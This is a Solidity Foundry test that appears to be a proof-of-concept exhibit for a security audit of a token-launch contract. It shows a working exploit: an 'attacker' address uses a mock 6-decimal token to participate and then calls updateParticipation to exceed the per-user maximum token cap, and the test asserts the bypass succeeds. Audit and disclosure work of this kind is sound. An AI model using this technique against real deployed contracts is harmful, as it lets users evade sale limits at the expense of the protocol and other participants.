// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

contract Mock6_231_L06_r1 is ERC20 {
    constructor() ERC20("Mock6", "M6") {}

    function decimals() public pure override returns (uint8) {
        return 6;
    }

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract Exploit_231_L06_r1 is ExhibitHarness {
    Mock6_231_L06_r1 internal token6;
    address internal attacker;
    bytes32 internal groupId = bytes32("group6");
    bytes32 internal partId = bytes32("part6");
    bytes32 internal newPartId = bytes32("newpart6");
    bytes32 internal userId = bytes32("user6");
    uint256 internal constant MAX_USER = 3000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        token6 = new Mock6_231_L06_r1();
        attacker = address(0xA11CE);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(token6));

        token6.mint(attacker, 10000e6);

        _createGroup();
        _participate();
        _update();

        ParticipationInfo memory info = launch.getParticipationInfo(newPartId);
        assertGt(info.tokenAmount, MAX_USER, "maxTokenAmountPerUser bypass failed");
        assertEq(info.tokenAmount, 5000e18, "unexpected token amount");
    }

    function _createGroup() private {
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: MAX_USER,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(
            groupId,
            address(token6),
            CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true}),
            settings
        );
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(token6),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        token6.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: partId,
            newLaunchParticipationId: newPartId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 5000e18,
            currency: address(token6),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
